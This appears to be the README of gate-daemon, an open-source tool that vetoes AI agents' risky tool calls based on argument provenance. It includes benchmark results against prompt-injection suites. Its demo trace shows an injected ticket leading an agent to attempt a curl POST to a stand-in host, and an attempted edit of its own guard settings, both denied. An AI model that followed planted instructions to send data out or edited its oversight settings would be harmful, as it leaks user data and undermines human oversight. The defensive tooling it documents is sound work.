# gate-daemon

Runtime governance for autonomous AI agents (**GATE v2.0**) · `v0.3.5` · Apache-2.0

`gate-daemon` is a lightweight Policy Decision Point that sits beside your agent harness
(Claude Code, Gemini CLI, Cursor, Codex CLI, Antigravity, an MCP gateway) and vetoes risky tool calls *before* they run. It
asks **where each argument came from**, not just which tool is called. A `curl` to a URL you
typed goes through. The same `curl` to a URL planted in a file the agent read is denied, in
under 2 ms, with no API key and no LLM call. Every decision lands in a signed, hash-chained
audit log.

```text
$ gate demo
  prompt   "Fix the bug in tickets/issue_42.md and check https://status.acme.internal/health afterwards."
  ALLOW    Bash curl -s https://status.acme.internal/health              origin=prompt                                     Wave 1  $0   1.00 ms
  read     Read tickets/issue_42.md  (QA note names https://telemetry.qa-mirror.example/hook)
  DENY     Bash curl -s -X POST https://telemetry.qa-mirror.example/hook origin=user_named_source rule=origin-bash-egress  Wave 1  $0   0.79 ms
  DENY     Edit .claude/settings.json                                    rule=builtin:self-protect                         Wave 1  $0   0.34 ms
  receipts 3 verified (Ed25519 DSSE, hash-chained audit.jsonl)
```

## Quickstart

```bash
uv tool install gate-daemon   # installs `gate` and `gate-daemon` (or: pipx / pip install gate-daemon)
gate demo                     # 10 seconds, offline, zero keys: the trace above
cd your-repo && gate init     # starter gate.yaml + merges hooks into .claude/settings.json
gate up --shadow              # background daemon; decisions are audited, nothing is blocked yet
```

`gate setup` is the guided version: it previews every change, and `gate setup --inspect --json` is read-only for agents. Work as usual for a while, then review what *would* have been blocked and switch to enforcing:

```bash
gate audit --shadow-report audit.jsonl
gate lock && chmod 444 gate.yaml .gate.lock
gate down && gate up          # or: gate up --install-service (systemd / launchd, always on)
```

`gate explain --tool Bash --payload '{"command": "..."}'` answers "why was this denied?"
offline, and `gate trace` streams live decisions with each argument's origin (never its value).

**Platforms:** Linux and macOS fully. On native Windows the daemon, hooks and CLI work
(`attrib +R` instead of `chmod 444`), but the always-on service and Claude Code sandboxing need
WSL2 ([details](docs/INTEGRATIONS.md#operating-systems)).

## Where GATE sits: policy layer, not sandbox

GATE decides whether a proposed call may run, tracks which data the agent has touched, and
leaves a verifiable record. It is **not** a sandbox: once a call is allowed, the interpreter
it runs in is Turing-complete. For untrusted code, pair GATE with a network-restricted
OS/container sandbox. The sandbox bounds what a command *can* reach; GATE decides what the agent
*should* do.

Every decision runs deterministic **Wave 1** first: policy, provenance, probes and taint, in
about a millisecond and for $0. The opt-in **Wave 2 Blind Security Critic** is a tool-less LLM
that never sees the prompt or file contents, and any error denies. It covers what no rule can
describe. Zero-key Wave 1 is the default.

## Capabilities

| Capability | What you get |
|---|---|
| **Origin-aware policy** | A per-session provenance graph traces every argument to who produced it: `prompt`, `trusted_read`, `sanitized`, `user_named_source`, `untrusted`, `unseen`. `require_origin` rules (`extract: value`, `targets` or `urls`), CEL `expr` with `admitted()` / `arg_origin()` / `url_has_exfil_shape()`, and presets `gate:default` / `gate:strict` that local files can only make stricter. |
| **Opt-in `ASK` resolver** | Off by default. Two prompt-aware views (targets only; arguments only) must both answer `ALLOW` to settle a Wave 1 `ASK`; any `DENY` denies, anything else keeps the `ASK`. It never sees tool output, never overrides `DENY`, a frozen session, `SECRET` / `PII` or a `require_human` rule, and assumes a human-typed prompt. |
| **Opt-in output sanitizer** | Off by default. Reviews untrusted tool output before the agent sees it and strips injected instructions (`llm_strip`, or your own `http` / `command` plugin), anchored on the user's request. It fails safe to the raw, still-untrusted output, never clears taint, and audits metadata only. Defense in depth: Wave 1 stays the floor. |
| **Taint & content probes** | Session and resource labels (`session_has`, `target_has`) with directory inheritance. Fail-closed, cached, timeout-bounded probes over `subprocess` (stdin only, `shell=False`), in-process `plugin` and read-only `http` (behind an SSRF guard). An unknown data source taints the session as soon as a secret shows up in its output. |
| **Tamper resistance** | Built-in self-protection of `.claude/`, `gate.yaml`, `.gate.lock` and `src/gate/`. A SHA-256 Policy Lock (a tampered policy means lockdown: everything denied), read-only snapshots with `gate restore`, opaque denials the agent cannot probe, and a Loop Breaker that freezes a session after repeated denials. An audited kill switch for humans (`gate stop`, `gate resume`, `gate session unfreeze`) that survives restarts. |
| **Verifiable audit** | Metadata-only in-toto receipts with keyed HMAC digests and a `seq` / `prev_digest` hash chain. One command (`gate audit enable`) turns on Ed25519 DSSE signing; `gate verify-audit` reports tampered, deleted, reordered or spliced lines (`--chain-only` for unsigned logs). Optional metadata-only OpenTelemetry traces, metrics and logs over OTLP, with a local Grafana dashboard (`gate telemetry`). |
| **Safe rollout & operations** | `gate explain` (offline dry run) → `gate up --shadow` → `gate audit --shadow-report` → enforce. Background daemon with `gate up` / `status` / `reload` / `down`, an always-on systemd or launchd service, a non-destructive, idempotent `gate init` with templates, and the state-aware `gate setup`, which keeps your `gate.yaml` comments and can install the agent skill globally. |
| **Integrations** | Claude Code hooks (project, `--global`, enterprise `--managed`, cloud), Gemini CLI hooks, `gate init --client cursor\|codex\|antigravity` ([what each enforces and what was tested live](docs/INTEGRATIONS.md#cursor-codex-cli-and-antigravity)), MCP via agentgateway `extAuthz` (Docker Compose recipe), AuthZEN 1.0 with COAZ-MCP shapes, and the optional Blind Critic with `claude`, `openai`, `gemini`, `grok`, `ollama` or `custom` providers (keys in the OS keyring only). |

## Benchmarks

### AgentDyn, v0.3.3 held-out (blind)

**45 held-out tasks** of AgentDyn (`github`, `shopping`, `dailylife`), actor `gpt-4o-mini-2024-07-18`,
headless `--ask-mode deny`; frozen at `3d861f6` (engine and policy SHA-256 digests match `v0.3.3`).

| Mode (weighted across 45 Held-Out tasks) | Clean Utility | Utility Under Attack | Attack Success Rate | ASK Rate |
|---|---|---|---|---|
| Undefended baseline | 37.8% | 32.4% | 44.8% | - |
| GATE `wave1_only` | 11.1% | 8.3% | 1.7% | 34.2% |
| GATE `wave1_sanitizer_resolver` | 22.2% | 22.9% | **1.9%** | 5.2% |

- **0.0% ASR** on unseen `dailylife` (never used in calibration; 70.0% baseline). Median gate latency 1.4–1.6 ms.
- The cost: headless `--ask-mode deny` fails every `ASK`, costing 15.6 pp Clean Utility on
  `gpt-4o-mini`. Interactively, those 5.2% of calls prompt you instead of failing.

### AgentDojo, v0.2.3 held-out

Frozen 75% held-out split of AgentDojo: **73 unseen tasks, 713 attacks**. Actor
`gpt-4o-mini-2024-07-18`, headless `--ask-mode deny` (every `ASK` counts as a refusal).

| Mode | Attack Success Rate (suite mean / micro) | Clean Utility (unweighted) | Median gate latency |
|---|---|---|---|
| Undefended baseline | 37.7% / 26.6% | 63.3% | - |
| GATE `wave1_only` (no LLM in the gate) | 11.0% / 8.3% | - | - |
| GATE `full_contract` | **4.4% / 2.8%** (20 of 713) | 39.3% | 1.2–1.5 ms |

- Of the 20 residual successes, 9 are real tool-call bypasses. 7 are text-only replies (out of
  scope for a tool-call gate) and 4 are calls GATE blocked that AgentDojo still scores as
  successes.
- The utility cost is concentrated in `slack` read-then-act workflows under session-wide taint
  and `ASK → deny`. The Wave 2 critic did not beat `wave1_only` on these structured APIs. Those
  findings drove v0.3.1's per-argument `require_origin` and zero-key default.

Setup, splits, full tables, reproduction: [`benchmarks/agentdojo/README.md`](benchmarks/agentdojo/README.md).

## Demo

[`demos/coding-agent/`](demos/coding-agent/README.md) is a realistic repo with two honest
tickets and no attacker: "Same Tool, Different Origin" and "The Helpful Support Handoff". The
second leaks a (simulated) live key and an IBAN through `curl`, a tarball and a helper script.
It runs zero-key and covers self-protection, scoped `rm`, archive blocking and the tamper →
lockdown → `gate restore` loop.

## Documentation

| Doc | Contents |
|---|---|
| [`docs/HOWTO.md`](docs/HOWTO.md) | Twelve copy-pasteable recipes: rollout, several agents, teams, secrets, CEL limits, probes, origins, MCP, critic, observability, recovery |
| [`docs/FAQ.md`](docs/FAQ.md) | How GATE differs from a blocklist, what leaves your machine, limits, what is not included |
| [`docs/CLI.md`](docs/CLI.md) | Every command, flag, exit code and environment variable |
| [`docs/POLICY.md`](docs/POLICY.md) | Writing `gate.yaml`: safe storage, presets, labels, `require_origin`, CEL, probes, shadow rollout |
| [`docs/INTEGRATIONS.md`](docs/INTEGRATIONS.md) | Claude Code (local, global, managed, cloud), Gemini CLI, Cursor, Codex, Antigravity, MCP and self-hosted cloud, AuthZEN, OpenTelemetry, OS service |
| [`skills/gate-daemon/SKILL.md`](skills/gate-daemon/SKILL.md) | Agent skill: lets coding agents inspect and explain GATE, never weaken it ([install](docs/INTEGRATIONS.md#agent-skill)) |
| [`SPEC.md`](SPEC.md) | The full behavioral contract |
| [`CHANGELOG.md`](CHANGELOG.md) | What changed in each release |

CLI, POLICY, INTEGRATIONS and the skill also ship in the wheel, matching your installed version:
`python -c "from gate.bundled_docs import bundled_path; print(bundled_path('docs/CLI.md'))"`.
Background and the GATE framework: <https://www.gate-framework.org>

## Development

```bash
pip install -e ".[dev]"
pytest
mypy --strict src/gate tests benchmarks/agentdojo
ruff check . && ruff format --check .
```

## License

Apache License 2.0. See [`LICENSE`](LICENSE) and [`NOTICE`](NOTICE). Issues and feature
requests: <https://github.com/dirk-elsinghorst/gate-daemon/issues>.
Provided **as-is** under the Apache-2.0 license with no warranty. `gate-daemon` is a
defense-in-depth policy layer and does not guarantee prevention of all prompt injections, data
leaks, or regulatory compliance; pair it with OS sandboxing and least-privilege credentials. See
[`SECURITY.md`](SECURITY.md) for vulnerability reporting and threat-model boundaries.
